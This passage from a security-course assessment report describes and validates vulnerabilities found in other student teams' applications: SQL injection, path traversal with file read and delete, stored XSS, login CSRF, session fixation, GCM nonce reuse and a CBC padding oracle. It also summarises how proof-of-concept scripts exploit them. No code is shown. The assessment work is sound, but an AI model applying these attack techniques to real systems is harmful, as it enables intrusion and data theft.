| Team 2: "SQL injection in help search … the function that escapes LIKE wildcards does not protect the SQL string" | **Confirmed**, with two constraints v1 missed that break naive payloads: the term is substituted **twice**, and `_` is escaped to `\_` so identifiers containing underscores cannot be written. v2 supplies a working payload (T2-01). |
| Team 2: "path traversal via imported attachments" (`service.ts:223`, `storage.ts:20,27`) | **Confirmed, and the mechanism is more specific and more severe than stated**: the `insert` binds `attachment.filename` to `storage_path` instead of the random `storageKey`. Consequence is arbitrary file **read** *and* arbitrary file **delete** as root, and the exploit needs no crypto work at all — upload with a traversal filename, export, re-import (T2-02). |
| Team 2: "write permission also grants share management" | **Confirmed**, with the added repository-level detail that `upsert`/`delete` accept an `ownerId` and never use it (T2-04). |
| Team 2: "login CSRF via a shared OIDC challenge" | **Confirmed.** v2 adds that the reverse direction (stealing the victim's session) is **not** reachable, because the code is bound to the victim's PKCE verifier (T2-05). |
| Team 2: "AES-GCM nonce reuse within one backup" | **Confirmed and proven** by reproduction, with the crib (`serializeNote`'s fixed key order) and the forbidden-attack consequence added (T2-03). |
| Team 4: "SQL injection in relevance sort" | **Confirmed.** v2 adds what the exploit actually gets: result **ordering** and timing are the channels; UNION exfiltration is dropped by `NoteService`'s `byId` filter and stacked statements are rejected by PgJDBC (T4-02). |
| Team 4: "stored XSS via the HTML sanitizer — macros add attributes after the check; the serializer decodes entities" | **Confirmed and proven**, plus a third vector v1 missed: `title` is allow-listed and never validated, which is the simplest payload of the three, and `href` is checked on a normalised copy while the original is emitted (T4-01). |
| Team 4: "session fixation protection disabled … requires a third party to know or capture the id" | **Confirmed; the precondition is cheaper than v1 assumed.** Every team controls a sibling host under `rsbd.securitybydesign.top`, so a cookie with `Domain=.rsbd.securitybydesign.top` is accepted by Team 4's app (T4-04). |
| Team 4: "private notes readable via citations" | **Confirmed**, with the exact faulty branch and a precise precondition v1 omitted: the attacker must know the target note's random UUID (T4-03). |
| Team 4: "AES-GCM IV reuse between backup sections" | **Confirmed**, with the reason made explicit (`beginSection` returns a constant **and** `nextFrameIv` ignores `sectionName`) and the exploit path supplied (the manifest is almost entirely known plaintext, and `vaultUuid` is in the cleartext header) (T4-05). |
| Team 4: "incorrect reference management when reusing attachments" | **Confirmed, and the impact is cross-user**: because the `shared/<sha256>` namespace is global, driving the count to zero destroys another user's attachment, not just the importer's (T4-06). |
| v1 overall: 24 findings in a three-column table | v2 has 24 findings with mechanism, evidence, impact, prerequisites, remediation and validation status per finding, plus 30 documented non-issues so that no time is wasted re-investigating them. |
| v1 overall: Team 1's `searchArchivedReports` (SQLi), `renderEmbedPreview` (raw HTML), `deliverWebhook` (SSRF) and `readArchivedExport` (traversal) were not mentioned | Correctly omitted from the findings — all four are **dead code with no caller** (verified by grep). They are not recorded as findings. |

---

## 7. What this report does not yet contain

Tracked in `requirements.md`. In short: **no executable exploit scripts**, which §4.2 and §5.3(2.d) of the
assignment require, and **no live validation** against a deployed instance, because Docker is not reachable
from this environment. Every finding above is marked with exactly how far it was verified.


## 8. Part D: exploit scripts, and corrections produced by running them

Part D added 24 executable proof-of-concept scripts under `exploits/<team_nr>/<team_name>/`, one
`.md` per script, linked from the **Exploit** column of every table in §2. Running them against
deployed instances corrected three statements made earlier in this report. Each correction below was
produced by measurement, and the script that produced it is named.

### 8.1 T1-05 — the "no oracle" claim is refuted; severity raised Medium → High

§3 previously stated:

> *Padding oracle.* Bad padding, bad JSON and an owner mismatch all return HTTP 400 with the
> byte-identical body `Backup could not be processed`. No oracle.

That is wrong. `exploits/team1/secure-notes/attack/t1-05-live-backup-padding-oracle.py`, run against a
live instance, observes **two distinguishable bodies**: the bare string when `decryptBackup`
succeeds and JSON parsing then fails, and the rendered HTML error page from `server.js:213` when
`decryptBackup` itself throws. A sweep of all 256 values of the preceding ciphertext block returns
**exactly one** accepted value per position — a textbook CBC padding oracle. The victim's backup
plaintext was recovered in full **without `BACKUP_KEY`**, which the assignment places out of scope
(§3.4) and which the attack never touches. T1-05 is therefore a confidentiality break, not only an
integrity one, and is raised to **High**.

### 8.2 T3-02 — `/admin/debug/` is not exploitable; only `/debug/` is

`mysite/urls.py` registers `admin/` → `admin.site.urls` **before** `''` → `home.urls`, so
`/admin/debug/` resolves inside the Django admin and returns its login page.
`t3-02-debug-login-auth-bypass.py` measures both paths and only `/debug/` yields a session. The
finding's severity is unchanged — one unauthenticated path is enough — but the claim that both URLs
work is withdrawn.

### 8.3 T3-07 — `nosniff` and `Content-Disposition` are present, and neither mitigates

An earlier version of `t3-07-unrestricted-upload-stored-xss.py` gated on the *absence* of
`X-Content-Type-Options` and `Content-Disposition` and consequently reported the finding as not
exploitable. `django.views.static.serve` sends both. Measurement shows neither helps here:
`nosniff` stops a browser sniffing a type *different from the one declared*, and the declared type
for an uploaded `.html` is already `text/html`; and the header value is `Content-Disposition:
inline`, which asks the browser to render rather than download. `.html` and `.svg` uploads execute
in the application's origin. The verdict stands at High.

### 8.4 Which findings were validated against a running instance, and which could not be

Teams 1 and 3 were deployed natively in this environment and every one of their findings was
exercised live. The Team 1 scripts in `exploits/team1/secure-notes/attack/` log in through
Keycloak like a browser (no database access) and were also checked against a copy of Team 1's
code with each finding fixed, where every one of them reports `[NOT VULNERABLE]`. Team 4 was deployed locally with its own Docker Compose file and the `team04`
Keycloak realm, and every Team 4 finding was exercised live with the scripts in
`exploits/team4/ciphervault/attack/`, which log in through Keycloak and attack the running
application over HTTP. Team 2 could not be deployed: it needs Docker Compose (PostgreSQL + Keycloak +
the API), Docker is unavailable here and no embedded PostgreSQL build is published for the Python
version present.

Rather than assume exploitability, the Team 2 scripts verify offline every code condition the
exploit rests on. T2-03 is fully demonstrated offline, because the defect is in the backup file
format. Every script that could not complete its live leg prints `[INCONCLUSIVE]`, exits 2, and
states the reason. Per-finding status is in each script's `.md`.
